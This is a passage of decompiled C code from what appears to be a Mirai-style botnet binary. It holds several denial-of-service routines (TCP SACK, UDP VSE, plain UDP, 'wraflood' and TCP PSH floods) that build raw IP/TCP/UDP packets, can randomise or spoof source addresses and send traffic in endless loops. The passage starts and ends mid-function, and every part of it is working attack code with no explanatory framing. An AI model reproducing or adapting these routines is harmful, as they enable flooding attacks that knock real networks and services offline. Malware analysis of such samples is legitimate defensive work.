          uVar11 = extraout_EDX_01;
        }
      } while( true );
    }
    rand();
    pvVar9 = calloc(0xffff,1);
    *(void **)((int)pvVar6 + iVar12 * 4) = pvVar9;
    uVar5 = CONCAT11((char)sVar2,(char)((ushort)sVar2 >> 8));
    if (sVar2 == -1) {
      uVar5 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0);
    *(int *)((int)pvVar7 + iVar12 * 4) = __fd;
    if (__fd == -1) break;
    local_2c.sa_family = 2;
    local_2c.sa_data._0_2_ = SUB42(uVar15,0);
    local_2c.sa_data[2] = '\0';
    local_2c.sa_data[3] = '\0';
    local_2c.sa_data[4] = '\0';
    local_2c.sa_data[5] = '\0';
    bind(__fd,&local_2c,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      uVar10 = rand_next();
      uVar11 = (uVar10 >> (param_2[1].sa_data[2] & 0x1fU)) +
               (uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 << 0x18)
      ;
      *(uint *)(param_2->sa_data + 2) =
           uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 * 0x1000000;
    }
    iVar12 = iVar12 + 1;
    connect(__fd,param_2,0x10);
    uVar11 = extraout_EDX_00;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 0804be25 ----
void attack_tcpsack(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  short sVar14;
  undefined2 uVar15;
  void *pvVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  undefined4 uVar22;
  uint uVar23;
  uint uVar24;
  sockaddr *__addr;
  char local_5c;
  int local_20 [3];
  undefined4 uStack_14;
  
  uStack_14 = 0x804be2e;
  pvVar16 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar18 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_20[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_20,4);
    if (iVar20 != -1) {
      local_20[0] = 0;
      while( true ) {
        if ((int)(param_1 & 0xff) <= local_20[0]) break;
        rand();
        iVar20 = local_20[0];
        puVar21 = (undefined1 *)calloc(0xffff,1);
        *puVar21 = 0x45;
        *(undefined1 **)((int)pvVar16 + iVar20 * 4) = puVar21;
        *(undefined2 *)(puVar21 + 2) = 0x3c00;
        puVar21[1] = uVar1;
        *(ushort *)(puVar21 + 4) = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
        puVar21[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar21 + 6) = 0x40;
        }
        puVar21[9] = 6;
        *(undefined2 *)(puVar21 + 0x28) = 0x402;
        *(int *)(puVar21 + 0xc) = iVar19;
        *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(param_2 + 0x10 + iVar20 * 0x18);
        *(ushort *)(puVar21 + 0x14) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        *(ushort *)(puVar21 + 0x16) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(uint *)(puVar21 + 0x18) = (uint)CONCAT11((char)iVar17,(char)((uint)iVar17 >> 8));
        *(ushort *)(puVar21 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar21 + 0x20) & 0xc00f;
        uVar13 = rand_next();
        *(undefined4 *)(puVar21 + 0x2c) = 0xa080204;
        sVar14 = (uVar13 & 0xf) + 0x578;
        *(ushort *)(puVar21 + 0x2a) = CONCAT11((char)sVar14,(char)((ushort)sVar14 >> 8));
        uVar22 = rand_next();
        *(undefined4 *)(puVar21 + 0x38) = 0x6030301;
        *(undefined4 *)(puVar21 + 0x30) = uVar22;
        *(undefined4 *)(puVar21 + 0x34) = 0;
        local_20[0] = local_20[0] + 1;
      }
      do {
        for (local_20[0] = 0; local_20[0] < (int)(param_1 & 0xff); local_20[0] = local_20[0] + 1) {
          __buf = *(void **)((int)pvVar16 + local_20[0] * 4);
          uVar23 = local_20[0] * 0x18 + param_2;
          if (*(byte *)(uVar23 + 0x14) < 0x20) {
            uVar23 = *(uint *)(uVar23 + 0x10);
            uVar24 = rand_next();
            uVar23 = (uVar24 >> (*(byte *)(param_2 + 0x14 + local_20[0] * 0x18) & 0x1f)) +
                     (uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                     uVar23 << 0x18);
            uVar23 = uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                     uVar23 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar23;
          }
          if (iVar19 == -1) {
            uVar23 = rand_next();
            *(uint *)((int)__buf + 0xc) = uVar23;
          }
          if (sVar4 == -1) {
            uVar23 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar23;
          }
          if (sVar5 == -1) {
            uVar23 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar23;
          }
          if (sVar6 == -1) {
            uVar23 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar23;
          }
          if (iVar17 == 0xffff) {
            uVar23 = rand_next();
            *(uint *)((int)__buf + 0x18) = uVar23;
          }
          if (iVar18 == 0xffff) {
            uVar23 = rand_next();
            *(uint *)((int)__buf + 0x1c) = uVar23;
          }
          local_5c = (char)uVar7;
          if (local_5c != '\0') {
            uVar23 = rand_next();
            *(short *)((int)__buf + 0x26) = (short)uVar23;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14,uVar23,uVar23);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar15;
          uVar15 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)(local_20[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_vse @ 0804c22c ----
void attack_udp_vse(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined4 uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  undefined2 uVar8;
  void *pvVar9;
  undefined4 uVar10;
  int __fd;
  int iVar11;
  undefined1 *puVar12;
  uint uVar13;
  uint uVar14;
  sockaddr *__addr;
  int local_24;
  int local_20 [4];
  
  pvVar9 = calloc(param_1 & 0xff,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  uVar10 = table_retrieve_val(2,local_20);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_24 = 1;
    iVar11 = setsockopt(__fd,0,3,&local_24,4);
    if (iVar11 != -1) {
      iVar11 = 0;
      while (iVar11 < (int)(param_1 & 0xff)) {
        local_24 = iVar11;
        puVar12 = (undefined1 *)calloc(0x80,1);
        *puVar12 = 0x45;
        *(undefined1 **)((int)pvVar9 + iVar11 * 4) = puVar12;
        puVar12[1] = uVar2;
        *(ushort *)(puVar12 + 2) =
             CONCAT11((char)(local_20[0] + 0x20),(char)((uint)(local_20[0] + 0x20) >> 8));
        *(ushort *)(puVar12 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        puVar12[8] = uVar3;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar12 + 6) = 0x40;
        }
        uVar1 = LOCAL_ADDR;
        puVar12[9] = 0x11;
        *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
        *(undefined4 *)(puVar12 + 0xc) = uVar1;
        *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(param_2 + 0x10 + iVar11 * 0x18);
        *(ushort *)(puVar12 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar12 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        iVar11 = local_20[0] + 0xc;
        uVar8 = CONCAT11((char)iVar11,(char)((uint)iVar11 >> 8));
        *(undefined2 *)(puVar12 + 0x18) = uVar8;
        util_memcpy(puVar12 + 0x20,uVar10,local_20[0],CONCAT22((short)((uint)iVar11 >> 0x10),uVar8))
        ;
        iVar11 = local_24 + 1;
      }
      do {
        for (local_24 = 0; local_24 < (int)(param_1 & 0xff); local_24 = local_24 + 1) {
          __buf = *(void **)((int)pvVar9 + local_24 * 4);
          uVar13 = local_24 * 0x18 + param_2;
          if (*(byte *)(uVar13 + 0x14) < 0x20) {
            uVar13 = *(uint *)(uVar13 + 0x10);
            uVar14 = rand_next();
            uVar13 = (uVar14 >> (*(byte *)(param_2 + 0x14 + local_24 * 0x18) & 0x1f)) +
                     (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18);
            uVar13 = uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar13;
          }
          if (sVar5 == -1) {
            uVar13 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar13;
          }
          if (sVar6 == -1) {
            uVar13 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar13;
          }
          if (sVar7 == -1) {
            uVar13 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar13;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar8 = checksum_generic(__buf,0x14,uVar13,uVar13);
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar8;
          uVar8 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_20[0] + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar8;
          __addr = (sockaddr *)(local_24 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_20[0] + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 0804c564 ----
void attack_udp_plain(uint param_1,sockaddr *param_2,undefined1 param_3,undefined4 param_4)

{
  byte bVar1;
  short sVar2;
  short sVar3;
  ushort uVar4;
  undefined2 uVar5;
  void *pvVar6;
  void *pvVar7;
  uint uVar8;
  void *pvVar9;
  int __fd;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint extraout_EDX;
  uint extraout_EDX_00;
  uint extraout_EDX_01;
  sockaddr *psVar13;
  byte bVar14;
  uint uVar15;
  sockaddr local_2c;
  undefined4 uStack_14;
  
  bVar14 = 0;
  uStack_14 = 0x804c56d;
  pvVar6 = calloc(param_1 & 0xff,4);
  pvVar7 = calloc(param_1 & 0xff,4);
  sVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x1000);
  bVar1 = attack_get_opt_int(param_3,param_4,1,1);
  psVar13 = &local_2c;
  for (iVar12 = 4; iVar12 != 0; iVar12 = iVar12 + -1) {
    psVar13->sa_family = 0;
    psVar13->sa_data[0] = '\0';
    psVar13->sa_data[1] = '\0';
    psVar13 = (sockaddr *)((int)psVar13 + ((uint)bVar14 * -2 + 1) * 4);
  }
  uVar11 = (uint)(ushort)(sVar3 + 1U);
  uVar15 = (uint)CONCAT11((char)sVar3,(char)((ushort)sVar3 >> 8));
  if ((ushort)(sVar3 + 1U) == 0) {
    uVar4 = rand_next(uVar15);
    uVar15 = (uint)uVar4;
    uVar11 = extraout_EDX;
  }
  iVar12 = 0;
  while( true ) {
    if ((int)(param_1 & 0xff) <= iVar12) {
      uVar15 = (uint)bVar1;
      do {
        for (uVar10 = 0; (param_1 & 0xff) != uVar10; uVar10 = uVar10 + 1) {
          pvVar9 = *(void **)((int)pvVar6 + uVar10 * 4);
          if ((char)uVar15 != '\0') {
            rand_str(pvVar9,uVar8 & 0xffff,uVar11,uVar11);
          }
          send(*(int *)((int)pvVar7 + uVar10 * 4),pvVar9,uVar8 & 0xffff,0x4000);
          uVar11 = extraout_EDX_01;
        }
      } while( true );
    }
    pvVar9 = calloc(0xffff,1);
    *(void **)((int)pvVar6 + iVar12 * 4) = pvVar9;
    uVar5 = CONCAT11((char)sVar2,(char)((ushort)sVar2 >> 8));
    if (sVar2 == -1) {
      uVar5 = rand_next(uVar15);
    }
    *(undefined2 *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0x11);
    *(int *)((int)pvVar7 + iVar12 * 4) = __fd;
    if (__fd == -1) break;
    local_2c.sa_family = 2;
    local_2c.sa_data._0_2_ = SUB42(uVar15,0);
    local_2c.sa_data[2] = '\0';
    local_2c.sa_data[3] = '\0';
    local_2c.sa_data[4] = '\0';
    local_2c.sa_data[5] = '\0';
    bind(__fd,&local_2c,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      uVar10 = rand_next();
      uVar11 = (uVar10 >> (param_2[1].sa_data[2] & 0x1fU)) +
               (uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 << 0x18)
      ;
      *(uint *)(param_2->sa_data + 2) =
           uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 * 0x1000000;
    }
    iVar12 = iVar12 + 1;
    connect(__fd,param_2,0x10);
    uVar11 = extraout_EDX_00;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 0804c73f ----
void attack_wraflood(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  char cVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  short sVar9;
  short sVar10;
  short sVar11;
  undefined2 uVar12;
  void *pvVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  undefined1 *puVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  sockaddr *__addr;
  undefined4 extraout_ECX;
  uint uVar22;
  undefined1 *puVar23;
  undefined4 *puVar24;
  undefined4 *puVar25;
  byte bVar26;
  undefined4 uVar27;
  undefined4 uVar28;
  undefined4 uVar29;
  char local_d0;
  int local_8c;
  undefined4 local_85;
  char local_7e;
  char local_79;
  char local_78;
  char local_77;
  char local_76;
  undefined4 local_6c [9];
  undefined4 local_48 [13];
  undefined4 uStack_14;
  
  bVar26 = 0;
  uStack_14 = 0x804c748;
  rand_init();
  uVar22 = param_1 & 0xff;
  uVar27 = 4;
  uVar28 = extraout_ECX;
  uVar29 = extraout_ECX;
  pvVar13 = calloc(uVar22,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0,uVar22,uVar27,uVar28,uVar29);
  sVar9 = attack_get_opt_int(param_3,param_4,3,0xffff);
  local_d0 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar2 = attack_get_opt_int(param_3,param_4,5,0);
  sVar10 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar14 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar3 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  iVar16 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_8c = 1;
    iVar17 = setsockopt(__fd,0,3,&local_8c,4);
    if (iVar17 != -1) {
      iVar17 = 0;
      while (iVar17 < (int)(param_1 & 0xff)) {
        local_8c = iVar17;
        puVar18 = (undefined1 *)calloc(0x5e6,1);
        *puVar18 = 0x45;
        *(undefined1 **)((int)pvVar13 + iVar17 * 4) = puVar18;
        *(undefined2 *)(puVar18 + 2) = 0x4000;
        puVar18[1] = uVar1;
        *(undefined2 *)(puVar18 + 6) = 0x40;
        *(ushort *)(puVar18 + 4) = CONCAT11((char)sVar9,(char)((ushort)sVar9 >> 8));
        if (local_d0 == '\0') {
          uVar22 = rand_next();
          local_d0 = (char)((ulonglong)uVar22 % 0x1f) + 'd';
        }
        puVar18[8] = local_d0;
        if (cVar2 != '\0') {
          *(undefined2 *)(puVar18 + 6) = 0x40;
        }
        puVar18[9] = 6;
        *(int *)(puVar18 + 0xc) = iVar16;
        uVar28 = *(undefined4 *)(param_2 + 0x10 + local_8c * 0x18);
        puVar24 = &DAT_080bc080;
        puVar25 = local_48;
        for (iVar17 = 0xb; iVar17 != 0; iVar17 = iVar17 + -1) {
          *puVar25 = *puVar24;
          puVar24 = puVar24 + (uint)bVar26 * -2 + 1;
          puVar25 = puVar25 + (uint)bVar26 * -2 + 1;
        }
        puVar23 = &DAT_080bc0ac;
        puVar24 = &local_85;
        for (iVar17 = 0x19; iVar17 != 0; iVar17 = iVar17 + -1) {
          *(undefined1 *)puVar24 = *puVar23;
          puVar23 = puVar23 + (uint)bVar26 * -2 + 1;
          puVar24 = (undefined4 *)((int)puVar24 + (uint)bVar26 * -2 + 1);
        }
        *(undefined4 *)(puVar18 + 0x10) = uVar28;
        puVar24 = &DAT_080bc0e0;
        puVar25 = local_6c;
        for (iVar17 = 9; iVar17 != 0; iVar17 = iVar17 + -1) {
          *puVar25 = *puVar24;
          puVar24 = puVar24 + (uint)bVar26 * -2 + 1;
          puVar25 = puVar25 + (uint)bVar26 * -2 + 1;
        }
        *(ushort *)(puVar18 + 0x14) = CONCAT11((char)sVar10,(char)((ushort)sVar10 >> 8));
        *(ushort *)(puVar18 + 0x16) = CONCAT11((char)sVar11,(char)((ushort)sVar11 >> 8));
        *(uint *)(puVar18 + 0x18) = (uint)CONCAT11((char)iVar14,(char)((uint)iVar14 >> 8));
        puVar18[0x21] =
             (bVar7 & 1) * '\x02' | bVar8 & 1 | (bVar6 & 1) << 2 | (bVar5 & 1) << 3 |
             (bVar4 & 1) << 4 | (bVar3 & 1) << 5 | puVar18[0x21] & 0xc0;
        uVar22 = rand_next();
        local_85._3_1_ = (undefined1)local_6c[uVar22 % 9];
        uVar22 = rand_next();
        local_7e = (char)((ulonglong)uVar22 % 6) + '\x06';
        uVar22 = rand_next();
        local_79 = (char)((ulonglong)uVar22 % 0xfa) + '\x01';
        uVar22 = rand_next();
        local_78 = (char)((ulonglong)uVar22 % 0xfa) + '\x01';
        uVar22 = rand_next();
        local_77 = (char)((ulonglong)uVar22 % 0xfa) + '\x01';
        uVar22 = rand_next();
        local_76 = (char)((ulonglong)uVar22 % 0xfa) + '\x01';
        uVar22 = rand_next();
        *(ushort *)(puVar18 + 0x22) =
             CONCAT11((char)*(undefined2 *)(local_48 + uVar22 % 0xb),
                      (char)((ushort)*(undefined2 *)(local_48 + uVar22 % 0xb) >> 8));
        puVar24 = &local_85;
        puVar25 = (undefined4 *)(puVar18 + 0x28);
        for (iVar17 = 6; iVar17 != 0; iVar17 = iVar17 + -1) {
          *puVar25 = *puVar24;
          puVar24 = puVar24 + (uint)bVar26 * -2 + 1;
          puVar25 = puVar25 + (uint)bVar26 * -2 + 1;
        }
        puVar18[0x20] = puVar18[0x20] & 0xf | 0xb0;
        iVar17 = local_8c + 1;
      }
      do {
        for (local_8c = 0; local_8c < (int)(param_1 & 0xff); local_8c = local_8c + 1) {
          __buf = *(void **)((int)pvVar13 + local_8c * 4);
          uVar22 = local_8c * 0x18 + param_2;
          if (*(byte *)(uVar22 + 0x14) < 0x20) {
            uVar22 = *(uint *)(uVar22 + 0x10);
            uVar19 = rand_next();
            uVar22 = (uVar19 >> (*(byte *)(param_2 + 0x14 + local_8c * 0x18) & 0x1f)) +
                     (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 << 0x18);
            uVar22 = uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar22;
          }
          if (iVar16 == -1) {
            uVar22 = rand_next();
            uVar19 = rand_next();
            uVar20 = rand_next();
            uVar21 = rand_next();
            uVar22 = uVar21 & 0xff | uVar22 & 0xff000000 | uVar19 & 0xff0000 | uVar20 & 0xff00;
            *(uint *)((int)__buf + 0xc) = uVar22;
          }
          if (sVar9 == -1) {
            uVar22 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar22;
          }
          if (sVar10 == -1) {
            uVar22 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar22;
          }
          if (sVar11 == -1) {
            uVar22 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar22;
          }
          if (iVar14 == 0xffff) {
            uVar22 = rand_next();
            *(uint *)((int)__buf + 0x18) = uVar22;
          }
          if (iVar15 == 0xffff) {
            uVar22 = rand_next();
            *(uint *)((int)__buf + 0x1c) = uVar22;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14,uVar22,uVar22);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar12;
          uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2c00,0x2c);
          *(undefined2 *)((int)__buf + 0x24) = uVar12;
          __addr = (sockaddr *)(local_8c * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcppsh @ 0804cc6b ----
void attack_tcppsh(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  void *pvVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  long lVar22;
  uint uVar23;
  uint uVar24;
  undefined4 uVar25;
  sockaddr *__addr;
  int extraout_EDX;
  int iVar26;
  undefined4 uVar27;
  int extraout_EDX_00;
  undefined8 uVar28;
  int local_20 [3];
  undefined4 uStack_14;
  
  uStack_14 = 0x804cc74;
  pvVar15 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,1);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_20[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_20,4);
    if (iVar20 != -1) {
      iVar20 = 0;
      iVar26 = extraout_EDX;
      while( true ) {
        if ((int)(param_1 & 0xff) <= iVar20) break;
        local_20[0] = iVar20;
        puVar21 = (undefined1 *)calloc(0x5b2,1);
        *puVar21 = 0x45;
        *(undefined1 **)((int)pvVar15 + iVar20 * 4) = puVar21;
        puVar21[1] = uVar1;
        *(ushort *)(puVar21 + 2) =
             CONCAT11((char)(iVar18 + 0x28),(char)((uint)(iVar18 + 0x28) >> 8));
        *(ushort *)(puVar21 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        puVar21[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar21 + 6) = 0x40;
        }
        puVar21[9] = 6;
        *(int *)(puVar21 + 0xc) = iVar19;
        *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(param_2 + 0x10 + iVar20 * 0x18);
        *(ushort *)(puVar21 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar21 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(uint *)(puVar21 + 0x18) = (uint)CONCAT11((char)iVar16,(char)((uint)iVar16 >> 8));
        *(ushort *)(puVar21 + 0x20) =
             (uVar13 & 1) << 8 | 0xa0 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar21 + 0x20) & 0xc00f;
        lVar22 = rand();
        iVar26 = lVar22 % 0xffff;
        iVar20 = local_20[0] + 1;
        *(short *)(puVar21 + 0x22) = (short)iVar26;
      }
      do {
        for (local_20[0] = 0; local_20[0] < (int)(param_1 & 0xff); local_20[0] = local_20[0] + 1) {
          __buf = *(void **)((int)pvVar15 + local_20[0] * 4);
          uVar23 = local_20[0] * 0x18 + param_2;
          if (*(byte *)(uVar23 + 0x14) < 0x20) {
            uVar23 = *(uint *)(uVar23 + 0x10);
            uVar24 = rand_next();
            iVar26 = local_20[0] * 0x18;
            uVar23 = (uVar24 >> (*(byte *)(param_2 + 0x14 + iVar26) & 0x1f)) +
                     (uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                     uVar23 << 0x18);
            uVar23 = uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                     uVar23 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar23;
          }
          uVar28 = CONCAT44(iVar26,uVar23);
          if (iVar19 == -1) {
            uVar28 = rand_next();
            *(int *)((int)__buf + 0xc) = (int)uVar28;
          }
          if (sVar5 == -1) {
            uVar28 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar28;
          }
          if (sVar6 == -1) {
            uVar28 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar28;
          }
          if (sVar7 == -1) {
            uVar28 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar28;
          }
          if (iVar16 == 0xffff) {
            uVar28 = rand_next();
            *(int *)((int)__buf + 0x18) = (int)uVar28;
          }
          if (iVar17 == 0xffff) {
            uVar28 = rand_next();
            *(int *)((int)__buf + 0x1c) = (int)uVar28;
          }
